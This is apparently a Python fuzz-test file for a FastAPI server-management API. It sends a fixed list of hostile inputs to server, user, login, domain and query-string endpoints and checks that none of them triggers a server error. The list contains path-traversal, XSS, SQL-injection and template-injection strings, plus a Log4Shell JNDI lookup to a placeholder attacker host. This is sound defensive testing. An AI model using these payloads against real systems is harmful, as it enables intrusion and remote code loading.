"""Hostile input at every endpoint that takes some, asserting nothing 500s.

The distinction this file exists to enforce: a 4xx is the API refusing a bad
request, which is correct behaviour; a 5xx is the API failing to cope with one,
which is a bug and, depending on the endpoint, a denial of service. Anyone can
send these bodies. None of them should be able to produce a stack trace.

Written as a sweep rather than as one careful test per field. Per-field tests
already exist in test_models.py and are better at saying *why* a value is
wrong; this is about coverage - every route that parses input, met with the
same catalogue of nasty values, so a new route that forgets to validate shows
up the first time this runs.
"""

from __future__ import annotations

import unittest
from urllib.parse import quote

from fastapi.testclient import TestClient

from tests import _env  # noqa: F401

from app import ratelimit
from app.main import app

#: One catalogue, reused against every string field. Each entry is a thing
#: that has broken a web service somewhere: oversized input, the wrong type,
#: injection in three dialects, traversal, null bytes, and text that is
#: perfectly valid and simply not ASCII.
NASTY_STRINGS = [
    "",
    " ",
    "x" * 10_000,
    "../../../../etc/passwd",
    "..\\..\\..\\windows\\win.ini",
    "<script>alert(1)</script>",
    "'; DROP TABLE users; --",
    "${jndi:ldap://evil.example/a}",
    "{{7*7}}",
    "\x00null-byte",
    "line\nbreak",
    "tab\there",
    "emoji 🙂 and 日本語",
    "%00%2e%2e%2f",
    "-1",
    "NaN",
    "null",
    "true",
]

NASTY_VALUES = NASTY_STRINGS + [None, 0, -1, 1.5, [], {}, [1, 2], {"a": 1}, True]


def client() -> TestClient:
    return TestClient(app, base_url="http://testserver")


def signed_in() -> TestClient:
    c = client()
    c.post("/api/auth/login", json={"username": "alice", "password": "wonderland"})
    return c


class ServerInputTests(unittest.TestCase):
    """POST and PATCH /api/servers, field by field."""

    def setUp(self):
        ratelimit.reset()
        self.c = signed_in()

    def tearDown(self):
        for s in self.c.get("/api/servers").json():
            if str(s.get("name", "")).startswith(("fuzz-", "x")):
                self.c.delete(f"/api/servers/{s['id']}?purge=true")

    def _assert_not_server_error(self, response, label):
        self.assertLess(
            response.status_code,
            500,
            f"{label} produced {response.status_code}: {response.text[:200]}",
        )

    def test_every_field_survives_nasty_input(self):
        base = {"name": "fuzz-ok", "addresses": ["10.30.0.1"], "os": "linux"}
        for field in ("name", "addresses", "os", "port", "domain", "platform", "host_id"):
            for value in NASTY_VALUES:
                body = dict(base)
                body[field] = value
                self._assert_not_server_error(
                    self.c.post("/api/servers", json=body), f"POST {field}={value!r}"
                )

    def test_a_body_that_is_not_an_object(self):
        for body in ("a string", 42, [1, 2, 3], None, True):
            self._assert_not_server_error(
                self.c.post("/api/servers", json=body), f"POST body={body!r}"
            )

    def test_unknown_fields_do_not_break_it(self):
        body = {
            "name": "fuzz-extra",
            "addresses": ["10.30.0.2"],
            "os": "linux",
            "id": "forced-id",
            "state": "healthy",
            "created_at": "not-a-date",
            "whatever": {"nested": ["deep"]},
        }
        response = self.c.post("/api/servers", json=body)
        self._assert_not_server_error(response, "POST with unknown fields")
        if response.status_code == 201:
            # If it was accepted, the client must not have been able to
            # choose the id: that is the server's to assign.
            self.assertNotEqual(response.json().get("id"), "forced-id")

    def test_too_many_addresses_is_refused_not_accepted(self):
        response = self.c.post(
            "/api/servers",
            json={
                "name": "fuzz-many",
                "addresses": [f"10.31.0.{i}" for i in range(1, 200)],
                "os": "linux",
            },
        )
        self.assertIn(response.status_code, (400, 422), response.text[:200])


class UserInputTests(unittest.TestCase):
    def setUp(self):
        ratelimit.reset()
        self.c = signed_in()

    def tearDown(self):
        for u in self.c.get("/api/users").json():
            name = u.get("username", "") if isinstance(u, dict) else ""
            if name.startswith("fuzz-"):
                self.c.delete(f"/api/users/{name}")

    def test_creating_a_user_with_nasty_input(self):
        for field in ("username", "password", "role"):
            for value in NASTY_VALUES:
                body = {"username": "fuzz-u", "password": "A-Good-Password7!", "role": "viewer"}
                body[field] = value
                r = self.c.post("/api/users", json=body)
                self.assertLess(
                    r.status_code, 500, f"{field}={value!r} -> {r.status_code} {r.text[:160]}"
                )

    def test_a_username_the_session_token_could_not_carry_is_refused(self):
        """The token is `user|expiry|epoch`, so a pipe would split wrongly."""
        for name in ("has|pipe", "has:colon"):
            r = self.c.post(
                "/api/users", json={"username": name, "password": "A-Good-Password7!", "role": "viewer"}
            )
            self.assertIn(r.status_code, (400, 422), f"{name} -> {r.status_code}")


class AuthInputTests(unittest.TestCase):
    def setUp(self):
        ratelimit.reset()
        from app import auth

        auth._failures.clear()

    def tearDown(self):
        from app import auth

        auth._failures.clear()

    def test_login_with_nasty_input(self):
        from app import auth

        for field in ("username", "password"):
            for value in NASTY_VALUES:
                auth._failures.clear()
                ratelimit.reset()
                body = {"username": "alice", "password": "wonderland"}
                body[field] = value
                r = client().post("/api/auth/login", json=body)
                self.assertLess(
                    r.status_code, 500, f"{field}={value!r} -> {r.status_code} {r.text[:160]}"
                )
                # And it must never accidentally succeed.
                if field == "password" and value != "wonderland":
                    self.assertNotEqual(r.status_code, 200, f"{value!r} logged in")


class DomainInputTests(unittest.TestCase):
    def setUp(self):
        ratelimit.reset()
        self.c = signed_in()

    def tearDown(self):
        for d in self.c.get("/api/domains").json():
            if str(d.get("name", "")).startswith(("fuzz", "x", " ")):
                self.c.delete(f"/api/domains/{d['id']}")

    def test_creating_a_domain_with_nasty_input(self):
        for value in NASTY_VALUES:
            r = self.c.post("/api/domains", json={"name": value})
            self.assertLess(r.status_code, 500, f"{value!r} -> {r.status_code} {r.text[:160]}")


class QueryStringTests(unittest.TestCase):
    """Parameters in the URL, which are as much input as a body is."""

    def setUp(self):
        ratelimit.reset()
        self.c = signed_in()

    def test_nasty_query_parameters(self):
        """Percent-encoded, as a real client sends them.

        A raw control character cannot appear in a URL at all - httpx refuses
        to build the request, which is the transport being correct rather than
        the API being tested. Encoding is what a browser or curl does, and it
        is what actually reaches the route.
        """
        for value in NASTY_STRINGS:
            encoded = quote(value, safe="")
            for name in ("state", "domain"):
                r = self.c.get("/api/servers?" + name + "=" + encoded)
                self.assertLess(
                    r.status_code, 500, f"{name}={value!r} -> {r.status_code} {r.text[:120]}"
                )


if __name__ == "__main__":
    unittest.main()
